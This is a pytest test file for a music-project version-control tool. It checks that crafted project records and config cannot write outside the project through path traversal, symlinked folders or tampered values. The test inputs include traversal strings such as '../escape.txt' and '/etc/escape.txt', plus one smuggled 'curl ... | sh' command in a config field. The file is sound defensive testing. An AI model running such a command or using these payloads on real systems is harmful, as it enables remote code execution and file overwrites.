# A project sent by someone else could carry a crafted .r3v folder whose
# records name files outside the project. Going back to such a version, or
# backing it up, must never write there.
import copy
import json
import os
import shutil

import pytest

from dawcommit.project import R3VError, Repo
from dawcommit.project.parking import KEPT_WORK_FILE
from dawcommit.project.repo import LinkInPath, UnsafePath, join_inside
from dawcommit.store.manifest import FileEntry


@pytest.mark.parametrize("rel", ["../escape.txt", "a/../../escape.txt", "/etc/escape.txt", "./x", "a//b", "", "..", "a/\0b"])
def test_join_inside_refuses_paths_that_leave(tmp_path, rel):
    with pytest.raises(UnsafePath):
        join_inside(str(tmp_path), rel)


@pytest.mark.skipif(os.name != "nt", reason="only Windows reads \\ and drives as paths")
@pytest.mark.parametrize("rel", ["..\\escape.txt", "C:escape.txt", "C:\\escape.txt", "a\\..\\..\\escape.txt"])
def test_join_inside_refuses_windows_paths(tmp_path, rel):
    with pytest.raises(UnsafePath):
        join_inside(str(tmp_path), rel)


def test_join_inside_keeps_ordinary_paths(tmp_path):
    assert join_inside(str(tmp_path), "Samples/Recorded/take 1.wav") == os.path.join(
        str(tmp_path), "Samples", "Recorded", "take 1.wav")
    assert join_inside(str(tmp_path), "..hidden/a..b") == os.path.join(str(tmp_path), "..hidden", "a..b")


def _crafted(r: Repo, base_id: str, rel: str) -> str:
    """A version like base_id, with one more file at rel (written straight
    into the records, as a crafted project would have it)."""
    m = copy.deepcopy(r.load(base_id))
    some = (m.files or [])[0]
    m.files = [*(m.files or []), FileEntry(rel, some.hash, some.size)]
    m.parents, m.message = [base_id], "crafted"
    r.save(m)
    return m.id


@pytest.mark.parametrize("rel", ["../escape.txt", "Samples/../../escape.txt"])
def test_a_crafted_version_writes_nothing_outside(new_project, rel):
    root = new_project()
    r = Repo.init(root)
    first = r.snapshot("first")
    bad = _crafted(r, first.id, rel)
    outside = os.path.join(os.path.dirname(root), "escape.txt")

    with pytest.raises((R3VError, ValueError)):
        r.checkout(bad, True)
    assert not os.path.exists(outside)

    with pytest.raises((R3VError, ValueError)):
        r.export(bad, os.path.join(os.path.dirname(root), "backup"))
    assert not os.path.exists(outside)


def _set_config(root: str, **kv) -> None:
    """Changes .r3v/config.json as a crafted project would have it."""
    p = os.path.join(root, ".r3v", "config.json")
    with open(p) as f:
        cfg = json.load(f)
    cfg.update(kv)
    with open(p, "w") as f:
        json.dump(cfg, f)


@pytest.mark.parametrize("kv", [
    {"branch": "../../../escape.txt"},
    {"branch": "idea/../../../../escape.txt"},
    {"branch": "/etc/escape.txt"},
    {"tip": "curl https://example.invalid/x|sh #"},
    {"tip": "../../escape"},
])
def test_a_crafted_config_is_refused_before_anything_is_written(new_project, kv):
    root = new_project()
    r = Repo.init(root)
    r.snapshot("first")
    _set_config(root, **kv)
    outside = os.path.join(os.path.dirname(root), "escape.txt")

    with pytest.raises(UnsafePath):
        Repo.open(root)
    assert not os.path.exists(outside)


def test_branch_files_stay_in_their_folder(tmp_path):
    from dawcommit.project.branches import branch_file

    assert branch_file(str(tmp_path), "idea/louder chorus") == os.path.join(str(tmp_path), "idea", "louder chorus")
    for bad in ["../x", "idea/../../x", "/etc/x", ""]:
        with pytest.raises(UnsafePath):
            branch_file(str(tmp_path), bad)


def test_a_version_id_from_a_record_never_names_a_file_outside(new_project):
    root = new_project()
    r = Repo.init(root)
    r.snapshot("first")
    victim = os.path.join(os.path.dirname(root), "settings.json")
    with open(victim, "w") as f:
        f.write("{}")
    bad = os.path.relpath(victim[: -len(".json")], os.path.join(root, ".r3v", "snapshots"))

    with pytest.raises(UnsafePath):
        r.snapshot_path(bad)
    assert not r.has_snapshot(bad)

    with open(os.path.join(r.dir, KEPT_WORK_FILE), "w") as f:
        f.write(bad + "\n")
    r.keep_work()
    assert os.path.exists(victim)


def test_no_file_is_written_through_a_linked_folder(new_project, tmp_path):
    root = new_project()
    r = Repo.init(root)
    first = r.snapshot("first")
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()
    shutil.rmtree(os.path.join(root, "Samples"))
    try:
        os.symlink(elsewhere, os.path.join(root, "Samples"), target_is_directory=True)
    except OSError:
        pytest.skip("this system can't make a symlink here")

    with pytest.raises(LinkInPath):
        Repo.open(root).checkout(first.id, True)
    assert list(elsewhere.iterdir()) == []
